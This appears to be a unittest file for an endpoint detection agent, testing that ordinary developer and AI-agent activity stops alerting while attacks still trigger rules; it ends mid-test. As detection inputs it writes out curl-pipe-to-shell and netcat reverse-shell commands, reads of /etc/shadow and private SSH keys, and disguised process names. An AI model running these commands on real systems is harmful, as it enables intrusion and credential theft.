#!/usr/bin/env python3
"""Everyday activity that used to alert, and the attacks next to it that must still alert (1.18.4).

Each case comes from a real five-day queue of 4,000 alerts on a developer's Mac: Chrome and Claude running helpers
under another name, a project copied into /tmp, an AI coding agent writing scripts, a package build that has a
LaunchAgents folder in it. Every exclusion here is paired with what it must not hide.

Pure stdlib. Run from the repo root:  python3 -m unittest discover -s tests -v
"""
import json
import os
import re
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
import agent  # noqa: E402

MAC = hasattr(agent, "name_is_expected")
PIPE = "curl http://x.example/a | sh"


def rule(rid):
    return next(r for r in agent.BUILTIN_RULES if r["id"] == rid)


def proc(label="zsh", cmdline="", ancestry="launchd > zsh", **d):
    return {"type": "process", "label": label, "severity": "info", "score": 0, "reasons": [],
            "detail": dict({"cmdline": cmdline, "ancestry": ancestry, "exe": "/bin/" + label}, **d)}


def fires(rid, node):
    node = json.loads(json.dumps(node))
    agent.apply_node_rules(node, [rule(rid)])
    return any(h["id"] == rid for h in node["detail"]["rule_hits"])


def heredoc(reader, after="", body=PIPE):
    return "%s <<'EOF'\n%s\nEOF\n%s" % (reader, body, after)


class ScriptTextIsNotACommand(unittest.TestCase):
    def test_text_that_is_not_run(self):
        for c in (heredoc("cat > /tmp/notes.md"), heredoc("python3 -"), heredoc("cat > /tmp/a.py", "python3 /tmp/a.py"),
                  heredoc("cat > /tmp/a.py", "/opt/bin/python3.12 -B /tmp/a.py"), heredoc("node -"),
                  heredoc("python3 -").replace("\n", "\\012")):
            self.assertNotIn(PIPE, agent.command_text(c), c)
            self.assertFalse(fires("b-curlpipe", proc(cmdline=c)), c)

    def test_text_that_is_run_still_counts(self):
        shell = "import socket, pty\npty.spawn('/bin/sh')  # " + PIPE
        for c in (PIPE, heredoc("bash"), heredoc("sudo -u x bash -s"), heredoc("ssh host bash -s"), heredoc("crontab -"),
                  heredoc("cat > /tmp/a.sh", "sh /tmp/a.sh"), heredoc("cat > /tmp/a.py", "bash /tmp/a.py"),
                  heredoc("cat > /tmp/a", "/tmp/a"), heredoc("cat > a", "./a"), heredoc("cat > a", "chmod +x a"),
                  heredoc("cat > /tmp/a", "nohup /tmp/a &"), heredoc("cat > /tmp/a", "sudo bash /tmp/a"),
                  heredoc("cat > /tmp/a", "cp /tmp/a /tmp/b; sh /tmp/b"), heredoc("tee /tmp/a.sh", "chmod +x /tmp/a.sh"),
                  heredoc("cat > /etc/cron.d/x"), heredoc("cat >> ~/.zshrc"), heredoc("cat > b") + PIPE,
                  heredoc("sometool"), "cat <<EOF | bash\n" + PIPE + "\nEOF\n",
                  heredoc("python3 -", body=shell), heredoc("cat > r.py", "python3 r.py", body=shell)):
            self.assertIn(PIPE, agent.command_text(c), c)
            self.assertTrue(fires("b-curlpipe", proc(cmdline=c)), c)

    def test_a_file_that_may_be_run_under_another_name(self):
        w = "cat > /tmp/abc.sh"
        for rest in ("bash /tmp/a*", "bash /tmp/ab?.sh", "F=/tmp/abc; bash $F.sh", "F=/tmp/abc.sh\n\"$F\"", "sh \"$1\"",
                     "for f in /tmp/*; do sh $f; done", "/tmp/a*", "sudo -u x $F", "sudo sh /tmp/*.sh", ". $F", "source ${F}",
                     "ls /tmp/*.sh | xargs -n1 bash", "find /tmp -name 'a*' -exec sh {} ;", "bash -c \"$F\"", "eval $CMD",
                     "F=/tmp/x; F=/tmp/abc.sh; bash $F", "bash /tmp/{abc,d}.sh", "if true; then bash /tmp/a*; fi",
                     "case x in x) $F;; esac", "(cd /tmp; $F)", "echo $(bash $F)", "bash $(ls /tmp/*)", "echo $(date); $F", "sh < $F", "bash </tmp/a*"):
            self.assertIn(PIPE, agent.command_text(heredoc(w, rest)), rest)
            self.assertTrue(fires("b-curlpipe", proc(cmdline=heredoc(w, rest))), rest)
        for c in (heredoc("cat > r.py", "python3 $F", body="import socket, pty\npty.spawn('/bin/sh')  # " + PIPE),):
            self.assertIn(PIPE, agent.command_text(c), c)

    def test_notes_next_to_an_ordinary_build(self):
        w = "cat > docs/install.md"
        for rest in ("bash tests/*.sh", "for f in src/*.c; do cc -c $f; done", "S=build.sh; bash $S --out $DIR",
                     "git add -A && git commit -m \"$MSG\"", "cp docs/*.md $OUT/", "wc -l docs/*", "grep -rn x $SRC | head",
                     "ls *.md | xargs wc -l", "python3 $SCRIPT docs/install.md", "echo $(date) $HOME", "[ -f $F ] && rm $F",
                     "bash ./run.sh $ARGS", "echo $(cat $F) $(date) $HOME/x", "(cd x && make) && ls", "make -j${N} all", "V=$(cat VERSION)\necho $V"):
            self.assertNotIn(PIPE, agent.command_text(heredoc(w, rest)), rest)

    def test_the_first_thing_a_shell_does(self):
        text = "<<'EOF'\nnc -e /bin/sh 203.0.113.5 4444\nEOF\nsleep 1"
        for c in ("bash -c cat > /tmp/notes.md ", "/bin/zsh -lc cat > /tmp/notes.md ", "sudo sh -e -c cat > /tmp/notes.md "):
            self.assertNotIn("nc -e", agent.command_text(c + text), c)
        for c in ("bash -c bash ", "bash -c cat | sh ", "sh -c ssh host cat > /tmp/x ", "ssh host bash -c cat > /tmp/x ",
                  "bash -s x ", "sh -c sudo bash "):
            self.assertIn("nc -e", agent.command_text(c + text), c)
        self.assertIn("nc -e", agent.command_text("bash -c cat > /tmp/x.sh " + text + "; sh /tmp/x.sh"))

    def test_the_stored_command_line_is_untouched(self):
        c = heredoc("cat > /tmp/notes.md")
        n = proc(cmdline=c)
        agent.apply_node_rules(n, list(agent.BUILTIN_RULES))
        self.assertEqual(n["detail"]["cmdline"], c)

    def test_a_huge_or_unclosed_document_is_quick(self):
        for c in ("cat <<'EOF'\n" + "a b\n" * 60000, "x <<A " * 20000, "cat > f <<E\n" + "E x\n" * 50000,
                  "cat > f <<E\nx\nE\n" + "f " * 100000, "cat > f <<E\nx\nE\n" + "a=$b sh $c;" * 20000,
                  "cat > f <<E\nx\nE\n" + "a=b sh $a x* " * 18000, "cat > f <<E\nx\nE\n" + "sudo $a=b*" * 22000, "cat " + ">f " * 60000 + " <<E\nx\nE\nls", "<<" + "'\\" * 60000):
            t = time.monotonic()
            agent.command_text(c)
            self.assertLess(time.monotonic() - t, 2)

    def test_the_block_is_the_same_in_both_agents(self):
        other = os.path.join(ROOT, "linux", "agent.py") if MAC else os.path.join(os.path.dirname(ROOT), "agent.py")
        if not os.path.exists(other):
            self.skipTest("the other agent isn't here")
        cut = re.compile(r"# >>> command text for rules.*?# <<< command text for rules", re.S)
        with open(other, encoding="utf-8") as a, open(os.path.join(ROOT, "agent.py"), encoding="utf-8") as b:
            self.assertEqual(cut.search(a.read()).group(), cut.search(b.read()).group())


class RulesAnOlderAgentCanRead(unittest.TestCase):
    """The Mesh sends these rules to agents of any version. A Linux agent before 1.18.4 never matches a grouped
    condition, and every agent reads only the first 500 characters of a pattern."""

    def test_flat_and_short(self):
        for r in agent.BUILTIN_RULES:
            for c in r["conditions"]:
                if not MAC or r["id"] in ("b-lin-server-shell", "b-ai-agent-risky"):
                    self.assertNotIn("conditions", c, r["id"])
                if c.get("op") == "regex":
                    self.assertLessEqual(len(c["value"]), 500, r["id"])
                    re.compile(c["value"])

    def test_grouped_rules_match_on_this_agent(self):
        r = {"node_type": "process", "match": "all", "conditions": [
            {"field": "label", "op": "eq", "value": "sh"},
            {"match": "any", "conditions": [{"field": "cmdline", "op": "contains", "value": "one"},
                                            {"field": "cmdline", "op": "contains", "value": "two"}]}]}
        self.assertTrue(agent.rule_node_matches(r, proc("sh", "sh two")))
        self.assertFalse(agent.rule_node_matches(r, proc("sh", "sh three")))
        self.assertEqual(agent.clean_rule_conditions(r["conditions"]), r["conditions"])


class ServerShell(unittest.TestCase):
    def test_tools_people_work_from(self):
        for anc, label in (("launchd > ChatGPT > Codex (Aperitif) > codex > node_repl > codex", "node"),
                           ("launchd > Terminal > login > zsh > node", "sh"), ("systemd > sshd > bash > node", "sh"),
                           ("launchd > Code > Code Helper (Plugin) > node", "zsh"), ("systemd > node", "node"),
                           ("systemd > gnome-terminal-server > bash > java", "sh"), ("launchd > claude > bun", "bash")):
            self.assertFalse(fires("b-lin-server-shell", proc(label, ancestry=anc)), anc)

    def test_servers(self):
        for anc, label in (("systemd > node", "sh"), ("systemd > sh > node", "sh"), ("launchd > node", "zsh"),
                           ("containerd-shim > bun", "bash"), ("systemd > java", "curl"), ("nginx > php-fpm", "bash"),
                           ("systemd > sshd > bash > nginx", "sh"), ("systemd > node > sh", "curl")):
            self.assertTrue(fires("b-lin-server-shell", proc(label, ancestry=anc)), anc)


class AgentHighRiskAction(unittest.TestCase):
    ANC = "launchd > Claude > claude > zsh"
    TOOL = ("launchctl", "launchctl bootstrap gui/501 /tmp/a.plist") if MAC else ("systemctl", "systemctl --user enable a")

    def test_words_about_another_machine(self):
        for c in ("ssh vm 'sudo reboot'", "zsh -c eval 'ssh h \"sudo x\"'", "cat /Users/a/.ssh/id_ed25519.pub",
                  "curl -s http://x | shasum", heredoc("cat > /tmp/a.py", body="sudo launchctl load x")):
            self.assertFalse(fires("b-ai-agent-risky", proc(cmdline=c, ancestry=self.ANC)), c)

    def test_the_action_itself(self):
        for c in ("sudo -n true", "/usr/bin/sudo rm x", "cat /Users/a/.ssh/id_ed25519", "cat /etc/shadow", PIPE, self.TOOL[1]):
            self.assertTrue(fires("b-ai-agent-risky", proc(cmdline=c, ancestry=self.ANC)), c)

    def test_it_is_not_its_own_second_opinion(self):
        n = proc("sudo", "sudo -n true", self.ANC)
        agent.apply_node_rules(n, [rule("b-ai-agent-risky")])
        agent.correlate_ai_agent_lineage([n])
        self.assertEqual(n["severity"], "medium")
        n = proc("sh", "/bin/sh -c " + PIPE, self.ANC)
        agent.apply_node_rules(n, [rule("b-curlpipe")])
        agent.correlate_ai_agent_lineage([n])
        self.assertEqual(n["severity"], "high")
        self.assertTrue(any("Driven by an AI agent" in r["text"] for r in n["reasons"]))


class EncryptedArchive(unittest.TestCase):
    def test_a_file_name_is_not_the_zip_program(self):
        for c in ("rm osv-pypi.zip x && echo -e hi", "zip -r a.zip src", "rm a.zip; find . -print"):
            self.assertFalse(fires("b-archive-enc", proc(cmdline=c)), c)
        for c in ("zip -er out.zip docs", "/usr/bin/zip -P pw a.zip b", "zip -e a.zip b", "cd x && zip --password p a.zip b"):
            self.assertTrue(fires("b-archive-enc", proc(cmdline=c)), c)


class PersistenceFolders(unittest.TestCase):
    REAL = (["/Library/LaunchDaemons/a.plist", "/Users/u/Library/LaunchAgents/a.plist", "/Library/StartupItems/a/a",
             "/System/Volumes/Data/Library/LaunchDaemons/a.plist", "/private/var/root/Library/LaunchAgents/a.plist",
             "/Volumes/Disk/Library/LaunchDaemons/a.plist", "/etc/periodic/daily/x", "/private/etc/crontab", "/var/at/tabs/root"]
            if MAC else ["/etc/cron.d/x", "/etc/crontab", "/etc/systemd/system/a.service", "/usr/lib/systemd/system/a.service",
                         "/lib/systemd/system/a.service", "/home/u/.config/systemd/user/a.service",
                         "/root/.config/systemd/user/a.service", "/var/spool/cron/crontabs/root", "/etc/init.d/a"])

    def test_only_where_the_system_looks(self):
        for p in self.REAL:
            n = {"type": "file", "label": "x", "severity": "info", "detail": {"event": "create", "path": p}}
            self.assertTrue(fires("b-file-persist-write", n), p)
            n["detail"]["path"] = "/private/tmp/build/root" + p
            self.assertFalse(fires("b-file-persist-write", n), n["detail"]["path"])

    @unittest.skipUnless(MAC, "macOS")
    def test_launch_item_collector(self):
        c = agent.ESFCollector.__new__(agent.ESFCollector)
        c.homes = ["/Users/u", "/opt/homes/v"]
        for p in ("/Library/LaunchDaemons/a.plist", "/Users/z/Library/LaunchAgents/a.plist", "/opt/homes/v/Library/LaunchAgents/a.plist"):
            self.assertTrue(c._is_launch_item(p), p)
            self.assertEqual(c._file_node("create", p, "x", 1, 0)["severity"], "medium")
        for p in ("/private/tmp/t/Library/LaunchAgents/a.plist", "/Users/u/src/pkg/Library/LaunchDaemons/a.plist"):
            self.assertFalse(c._is_launch_item(p), p)
        self.assertTrue(c._watched("/private/tmp/t/Library/LaunchAgents/a.plist"), "still kept for hunting")


@unittest.skipUnless(MAC, "macOS: Linux asks the package database")
class ProcessNames(unittest.TestCase):
    def flagged(self, exe, cmd, cat="unknown", argv0=None):
        _, rs = agent.score_process({"exe": exe, "cmdline": cmd, "argv0": argv0}, {"category": cat, "trusted": True}, [], [])
        return any("differs from executable" in r["text"] for r in rs)

    def test_names_that_lead_back_to_the_file(self):
        self.assertFalse(self.flagged("/bin/bash", "/bin/sh /tmp/x -p 1"))
        self.assertFalse(self.flagged("/usr/bin/bsdtar", "tar -xf -") and os.path.exists("/usr/bin/tar"))
        for exe in ("/bin/zsh", "-zsh"):            # ps gives a login shell's name where its path would be
            self.assertFalse(self.flagged(exe, "-zsh"), exe)
        self.assertFalse(self.flagged("(mdworker_shared)", "/System/Library/x/mdworker_shared -s mdworker"))
        self.assertFalse(self.flagged("<defunct>", "(node_repl)"))
        with tempfile.TemporaryDirectory() as d:
            real = os.path.join(d, "Some App.app", "Library"); os.makedirs(real)
            os.makedirs(os.path.join(d, "Some App.app", "Public"))
            exe, link = os.path.join(real, "runner"), os.path.join(d, "Some App.app", "Public", "run")
            open(exe, "w").close(); os.symlink(exe, link)
            self.assertFalse(self.flagged(exe, link + " list"), "a path with a space in it, through a link")
            self.assertTrue(self.flagged(exe, os.path.join(d, "Some App.app", "Public", "other") + " list"))

    def test_hidden_names_still_count(self):
        for exe, cmd, argv0 in (("/tmp/.x/evil", "/usr/sbin/cupsd -l", None), ("/tmp/.x/evil", "/usr/sbin/cupsd /tmp/.x/evil", None),
                                ("/tmp/.x/evil", "sh -c x", None), ("/usr/bin/curl", "[kworker] http://x", "[kworker]"),
                                ("/Users/u/a", "/System/Library/CoreServices/Finder", None), ("/tmp/evil", "(kernel) -x", "(kernel)")):
            self.assertTrue(self.flagged(exe, cmd, argv0=argv0), (exe, cmd))

    def collector(self, *nodes):
        c = agent.ESFCollector.__new__(agent.ESFCollector)
        c.homes, c.lock, c.flagged_exec, c.flagged_file, c.counts = [], threading.Lock(), {}, {}, {}
        for i, (exe, cmd, argv0) in enumerate(nodes):
            n = c._exec_node(100 + i, {"exe": exe, "cmdline": cmd, "argv0": argv0, "start": time.time()}, 0.1)
            if n:
                c.flagged_exec[n["id"]] = (time.time(), n)
        return c

    class Signed:
        enabled = True

        def __init__(self, cat):
            self.cat, self.asked = cat, []

        def check_many(self, paths):
            self.asked += paths
            return {p: {"category": self.cat} for p in paths}

    def test_a_signed_app_that_already_exited(self):
        app = "/Applications/Claude.app/Contents/MacOS/claude"
        c = self.collector((app, "ugrep -G x", "ugrep"))
        self.assertEqual(len(c.snapshot()), 1)
        c.settle_names(self.Signed("developer-id"))
        self.assertEqual(c.snapshot(), [])

    def test_an_unsigned_one_keeps_its_finding(self):
        for cat in ("adhoc", "unsigned", "invalid", "missing", "signed"):
            c = self.collector(("/Users/u/bin/evil", "ugrep -G x", "ugrep"))
            c.settle_names(self.Signed(cat))
            self.assertEqual(len(c.snapshot()), 1, cat)

    def test_only_the_name_is_excused(self):
        c = self.collector(("/private/tmp/app", "ugrep x", "ugrep"), ("/Applications/A.app/a", "b http://u | sh; " + PIPE, "b"))
        c.settle_names(self.Signed("developer-id"))
        left = {n["label"]: n for n in c.snapshot()}
        self.assertEqual(sorted(left), ["a", "app"])
        self.assertIn("unusual location", left["app"]["reasons"][0]["text"])

    def test_a_system_program_under_a_made_up_name(self):
        c, s = self.collector(("/usr/bin/curl", "kworker http://x", "kworker")), self.Signed("apple")
        c.settle_names(s)
        self.assertEqual(len(c.snapshot()), 1)
        self.assertEqual(s.asked, [])

    def test_a_certificate_that_only_says_apple(self):
        calls = []

        def run(cmd, timeout=0):
            calls.append(cmd)
            if "-dvvv" in cmd:
                return 0, "", "Authority=Developer ID Application: Evil (AAAAAAAAAA)\nTeamIdentifier=AAAAAAAAAA"
            return (3 if any(a.startswith("-R=") for a in cmd) else 0), "", ""
        old, agent.run = agent.run, run
        try:
            got = agent.SignatureChecker()._classify(os.path.abspath(__file__))
        finally:
            agent.run = old
        self.assertEqual(got["category"], "signed")
        self.assertTrue(any("-R=anchor apple generic" in c for c in calls))

    def test_the_vendor_updater(self):
        n = {"type": "job", "label": "com.google.GoogleUpdater.wake", "severity": "info", "detail": {
            "program": "/Users/u/Library/Application Support/Google/GoogleUpdater/Current/GoogleUpdater"}}
        for cat, want in (("apple", False), ("developer-id", False), ("adhoc", True), ("unsigned", True), ("unknown", True)):
            n["detail"]["signature"] = {"category": cat}
            self.assertEqual(fires("b-la-updater-masq", n), want, cat)


class NewFiles(unittest.TestCase):
    closed = ()

    def monitor(self):
        m = agent.FileScanner.__new__(agent.FileScanner)
        m.lock, m.flagged, m.trees, m.is_closed = threading.Lock(), {}, {}, lambda nid: nid in self.closed
        m.awaiting, m._awaiting_saved = {}, True
        return m

    @staticmethod
    def node(path, score=35, text="New executable/script in a suspicious location", ioc=()):
        return {"id": "file:" + path, "type": "file", "label": os.path.basename(path), "score": score, "severity": "low",
                "reasons": [{"text": text, "mitre": "T1059", "weight": score}],
                "detail": {"path": path, "mtime": 5, "hashes": {"sha256": "a" * 64}, "vt": None, "ioc": list(ioc)}}

    def add(self, m, *paths):
        nodes = [self.node(p) for p in paths]
        for n in nodes:
            m.flagged[n["detail"]["path"]] = (time.time(), n)
        m._group_new_files(nodes, time.time())
        return [v[1] for v in m.flagged.values()]

    def test_a_copied_project_is_one_alert(self):
        m = self.monitor()
        got = self.add(m, *["/private/tmp/repo/tests/t%d.py" % i for i in range(300)])
        self.assertEqual(len(got), 1)
        d = got[0]["detail"]
        self.assertEqual((d["path"], d["file_count"], len(d["files"])), ("/private/tmp/repo", 300, agent.NEW_FILE_GROUP_LIST))
        self.assertEqual(got[0]["severity"], "low")
        first = got[0]["id"]
        got = self.add(m, "/private/tmp/repo/more.py")
        self.assertEqual([(n["id"], n["detail"]["file_count"]) for n in got], [(first, 301)])

    def test_closing_it_does_not_cover_what_comes_later(self):
        m = self.monitor()
        first = self.add(m, *["/private/tmp/repo/t%d.py" % i for i in range(9)])[0]["id"]
        self.closed = {first}
        got = [n["id"] for n in self.add(m, "/private/tmp/repo/implant.sh")]
        self.assertEqual(got, [first, "file:/private/tmp/repo/implant.sh"])
        got = [n for n in self.add(m, *["/private/tmp/repo/u%d.py" % i for i in range(5)]) if n["id"] != first]
        self.assertEqual([(n["id"], n["detail"]["file_count"]) for n in got
                          if n["detail"].get("folder")], [(first + ".2", 6)])

    def test_a_file_that_changes_again_is_one_file(self):
        m = self.monitor()
        for _ in range(6):
            got = self.add(m, "/private/tmp/repo/a.sh")
        self.assertEqual([n["id"] for n in got], ["file:/private/tmp/repo/a.sh"], "one file never makes a group")
        for name in "bcd":                                              # four different files, one scan each
            got = self.add(m, "/private/tmp/repo/%s.sh" % name)
        self.assertEqual([n["detail"]["file_count"] for n in got if n["detail"].get("folder")], [4])
        got = [n for n in self.add(m, "/private/tmp/repo/b.sh", "/private/tmp/repo/b.sh") if n["detail"].get("folder")]
        self.assertEqual([(n["detail"]["file_count"], [f["path"][-4:] for f in n["detail"]["files"]]) for n in got],
                         [(4, ["a.sh", "c.sh", "d.sh", "b.sh"])])
        self.closed = {got[0]["id"]}
        got = self.add(m, "/private/tmp/repo/b.sh")                     # an edit after closing is news again
        self.assertIn("file:/private/tmp/repo/b.sh", [n["id"] for n in got])

    def test_details_are_kept_only_for_the_files_listed(self):
        m = self.monitor()
        self.add(m, *["/private/tmp/repo/t%d.py" % i for i in range(500)])
        (_, files), = m.trees.values()
        self.assertEqual((len(files), sum(1 for f in files.values() if f)), (500, agent.NEW_FILE_GROUP_LIST))

    def test_a_few_files_keep_their_own(self):
        m = self.monitor()
        self.assertEqual(len(self.add(m, "/tmp/a.sh", "/tmp/one/b.sh", "/tmp/two/c.sh", "/tmp/three/d.sh")), 4)

    def test_grouped_by_the_first_folder(self):
        for p, want in (("/private/tmp/a/b/c.sh", "/private/tmp/a"), ("/private/tmp/c.sh", "/private/tmp"),
                        ("/Users/u/Downloads/x/y.sh", "/Users/u/Downloads/x"), ("/opt/.hid/a/b.sh", "/opt/.hid/a")):
            self.assertEqual(agent.new_file_tree(p), want)

    def test_anything_against_the_file_itself_stays_separate(self):
        self.assertTrue(agent.is_loose_file(self.node("/tmp/a.sh")))
        self.assertFalse(agent.is_loose_file(self.node("/tmp/a.sh", ioc=[{"feed": "x"}])))
        n = self.node("/tmp/a.pdf.sh")
        n["reasons"].append({"text": "Double extension — possible masquerade", "weight": 35})
        self.assertFalse(agent.is_loose_file(n))

    def test_no_file_action_on_a_folder(self):
        m = self.monitor()
        n = self.add(m, *["/private/tmp/repo/t%d.py" % i for i in range(9)])[0]
        n["severity"], n["detail"]["rule_hits"] = "high", [{"confidence": 4}]
        self.assertIsNone(agent.recommend_response(n))
        for a in ("quarantine", "delete_file"):
            self.assertIsNone(agent.derive_action_target(a, n, {a: {"applies": ["file"]}}))


class LateVirusTotalAnswers(unittest.TestCase):
    """VirusTotal usually answers after the scan that asked, and the scan skips a file that hasn't changed since."""

    class VT:
        enabled = True

        def __init__(self):
            self.answers, self.asked = {}, []

        def enqueue(self, kind, value, priority=10):
            self.asked.append(value)

        def get(self, kind, value):
            return self.answers.get(value, {"status": "queued"})

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = os.path.join(os.path.realpath(tmp.name), "tmp", "drop")      # a folder under a /tmp/
        os.makedirs(self.root)
        self.db = os.path.join(tmp.name, "h.db")
        self.vt = self.VT()
        skip = mock.patch.object(agent, "FS_SKIP_PREFIXES", ("/nowhere",))       # the test's folder is in one of these
        skip.start()
        self.addCleanup(skip.stop)
        self.mon = self.scanner()

    def scanner(self):
        history = agent.HistoryDB(enabled=True, path=self.db)
        enrich = type("E", (), {"vt": self.vt, "ioc": None})()
        m = agent.FileScanner(enrich, history, None, roots=[self.root])
        m._skip_dir = lambda p: False
        m.baseline_done = True
        return m

    def put(self, name, text=None):
        path = os.path.join(self.root, name)
        with open(path, "w") as f:
            f.write(text or "#!/bin/sh\necho %s\n" % name)
        return path

    def sha(self, path):
        return agent.hash_file(path)["sha256"]

    def scan(self):
        self.mon._scan(baseline=False)
        return self.nodes()

    def nodes(self):
        return {n["id"]: n for n in self.mon.snapshot()}

    def bad(self, sha, n=15):
        self.vt.answers[sha] = {"status": "done", "malicious": n, "pua_fraction": 0.0}

    def four(self):
        with mock.patch.object(agent, "score_file", lambda p, st: (35, [agent.reason(agent._LOOSE_REASONS[0], "T1059", 35)])):
            paths = [self.put("%s.sh" % c) for c in "abcd"]
            group, = self.scan().values()
        self.assertEqual((group["severity"], group["detail"]["file_count"]), ("low", 4))
        return paths, group["id"]

    def test_the_file_gets_its_own_alert_and_leaves_the_group(self):
        paths, gid = self.four()
        self.bad(self.sha(paths[1]))
        got = self.scan()                                               # nothing changed on disk
        self.assertEqual(got[gid]["detail"]["file_count"], 3)
        self.assertNotIn(paths[1], [f["path"] for f in got[gid]["detail"]["files"]])
        own, = [n for i, n in got.items() if i != gid]
        self.assertEqual((own["severity"], own["detail"]["path"]), ("high", paths[1]))
        self.assertIn("15 vendors", own["reasons"][-1]["text"])
        self.assertEqual(len(self.scan()), 2, "raised once")
        self.assertIsNotNone(agent.derive_action_target("quarantine", own, {"quarantine": {"applies": ["file"]}}))

    def test_it_is_open_though_the_earlier_alerts_were_closed(self):
        paths, gid = self.four()
        store = agent.TriageStore(os.path.join(self.root, "..", "t.json"))
        self.mon.is_closed = store.closed_by_operator
        own = "file:%s#%s" % (paths[0], agent.file_instance_token(paths[0]))
        store.set(gid, "closed", "Benign")
        store.set(own, "closed", agent.AUTO_CLOSE_SUB)                  # what auto-triage does with a low alert
        self.bad(self.sha(paths[0]))
        got = self.scan()
        self.assertEqual(got[gid]["detail"]["file_count"], 4, "a closed alert isn't rewritten")
        n, = [n for i, n in got.items() if i != gid]
        self.assertEqual(store.effective(n["id"])["status"], "open")

    def test_a_replaced_file_does_not_inherit_the_verdict(self):
        for how in ("edit", "replace", "remove"):
            with self.subTest(how):
                path = self.put(how + ".sh")
                old = self.sha(path)
                self.scan()
                if how != "edit":
                    os.remove(path)
                if how != "remove":
                    self.put(how + ".sh", "#!/bin/sh\necho something else entirely\n")
                self.bad(old)
                self.mon._settle_lookups()
                n, = [n for n in self.nodes().values() if n["detail"]["hashes"].get("sha256") == old and n["severity"] == "high"]
                self.assertTrue(n["detail"]["gone"])
                self.assertIn("earlier one", n["reasons"][-1]["text"])
                self.assertIsNone(agent.derive_action_target("quarantine", n, {"quarantine": {"applies": ["file"]}}))
                self.scan()
                self.assertIn(n["id"], self.nodes(), "a later scan of the new file doesn't replace it")
                new = [x for x in self.nodes().values() if x["detail"].get("path") == path and x["id"] != n["id"]]
                self.assertFalse(any("VirusTotal" in r["text"] for x in new for r in x["reasons"]))

    def test_content_changed_with_its_time_put_back(self):
        path = self.put("t.sh", "#!/bin/sh\necho AAAA\n")
        st, old = os.stat(path), self.sha(path)
        self.scan()
        with open(path, "r+") as f:
            f.write("#!/bin/sh\necho BBBB\n")
        os.utime(path, ns=(st.st_atime_ns, st.st_mtime_ns))
        self.bad(old)
        self.mon._settle_lookups()
        self.assertTrue(any(n["detail"].get("gone") for n in self.nodes().values()))

    def test_a_file_past_the_listed_ones(self):
        with mock.patch.object(agent, "score_file", lambda p, st: (35, [agent.reason(agent._LOOSE_REASONS[0], "T1059", 35)])):
            paths = [self.put("f%03d.sh" % i) for i in range(90)]
            group, = self.scan().values()
        listed = {f["path"] for f in group["detail"]["files"]}
        hidden = next(p for p in paths if p not in listed)
        self.bad(self.sha(hidden))
        got = self.scan()
        self.assertEqual(got[group["id"]]["detail"]["file_count"], 89)
        self.assertEqual([n["detail"]["path"] for i, n in got.items() if i != group["id"]], [hidden])

    def test_a_quiet_file_too(self):
        with mock.patch.object(agent, "score_file", lambda p, st: (0, [])):
            path = self.put("quiet.sh")
            self.assertEqual(self.scan(), {})
        self.bad(self.sha(path))
        self.assertEqual([n["severity"] for n in self.scan().values()], ["high"])

    def test_nothing_found_and_no_answer(self):
        paths, gid = self.four()
        self.vt.answers[self.sha(paths[0])] = {"status": "done", "malicious": 0}
        self.vt.answers[self.sha(paths[1])] = {"status": "notfound", "malicious": 0}
        self.vt.answers[self.sha(paths[2])] = {"status": "error"}
        self.assertEqual(list(self.scan()), [gid])
        self.assertEqual({k[0] for k in self.mon.awaiting}, set(paths[2:]), "an error isn't an answer")

    def test_it_survives_a_restart(self):
        paths, _ = self.four()
        self.mon.history.conn.close()
        self.mon, self.vt.asked = self.scanner(), []
        self.vt.answers = {self.sha(p): None for p in paths}            # the queue was lost with the process
        with mock.patch.object(agent.threading, "Thread"):
            self.mon.start()
        self.assertEqual(self.scan(), {})
        self.assertEqual(len(self.vt.asked), 4, "asked again")
        self.bad(self.sha(paths[3]))
        self.assertEqual([n["detail"]["path"] for n in self.scan().values()], [paths[3]])

    def test_it_reaches_history(self):
        paths, gid = self.four()
        self.bad(self.sha(paths[1]))
        own, = [i for i in self.scan() if i != gid]
        with mock.patch.object(agent, "collect_processes", dict), mock.patch.object(agent, "collect_network", dict):
            snap = agent.build_graph(no_sig=True, filescan=self.mon)
        h = self.mon.history
        h.record(snap)
        row = h.conn.execute("SELECT severity FROM alerts WHERE node_id=?", (own,)).fetchone()
        self.assertEqual(row and row[0], "high")
        self.assertEqual(h.conn.execute("SELECT severity FROM files WHERE path=?", (paths[1],)).fetchone()[0], "high")

    def test_a_lookup_turned_away_for_quota_is_asked_again(self):
        c = agent.VTClient.__new__(agent.VTClient)
        c.enabled, c.cache, c.pending, c.seq = True, {}, {}, 0
        c.lock = threading.Lock(); c.cv = threading.Condition(c.lock)
        used = [5]
        c._used_allowed_nolock = lambda: (used[0], 5, "x")
        c.enqueue("file", "s")
        self.assertEqual((c.cache[("file", "s")]["status"], len(c.pending)), ("capped", 0))
        used[0] = 0                                                     # the next day
        c.enqueue("file", "s")
        self.assertEqual(len(c.pending), 1)


class VersionedPaths(unittest.TestCase):
    A = ("/Applications/Google Chrome.app/Contents/Frameworks/G.framework/Versions/%s/Helpers/Google Chrome Helper"
         if MAC else "/home/u/.config/Claude/claude-code/%s/claude")
    B = ("/Users/u/Library/Application Support/Claude/claude-code/%s/claude.app/Contents/MacOS/claude"
         if MAC else "/home/u/.local/share/Tool/%s/bin/tool")
    SIG = {"category": "developer-id", "team": "EQHXZ8M8AV"} if MAC else {"category": "unpackaged"}

    def closed(self, a, b, tech=("T1036",), sig_b=None, tech_b=None):
        """Close `a` as benign; is `b`, another process, closed too?"""
        with tempfile.TemporaryDirectory() as d:
            s = agent.TriageStore(os.path.join(d, "t.json"))
            s.set("proc:1", "closed", "Benign", ntype="process", techniques=list(tech),
                  detail={"exe": a, "cmdline": "x", "signature": self.SIG})
            s = agent.TriageStore(s.path)                               # as after a restart
            return s.effective("proc:2", "process", {"exe": b, "cmdline": "y", "signature": sig_b or self.SIG},
                               list(tech_b or tech))["status"] == "closed"

    def test_a_closed_alert_stays_closed_after_an_update(self):
        self.assertTrue(self.closed(self.A % "149.0.7827.201", self.A % "158.0.8127.108"))
        self.assertTrue(self.closed(self.B % "2.1.335/b86f1352acdc", self.B % "2.1.337/f5064fa63cce"))
        self.assertTrue(self.closed(self.B % "2.1.335/b86f1352acdc", self.B % "2.1.337"))
        self.assertTrue(self.closed("/opt/x/bin/tool", "/opt/x/bin/tool"), "the same program, as always")

    def test_but_not_for_anything_else(self):
        a, b = self.A % "149.0.7827.201", self.A % "158.0.8127.108"
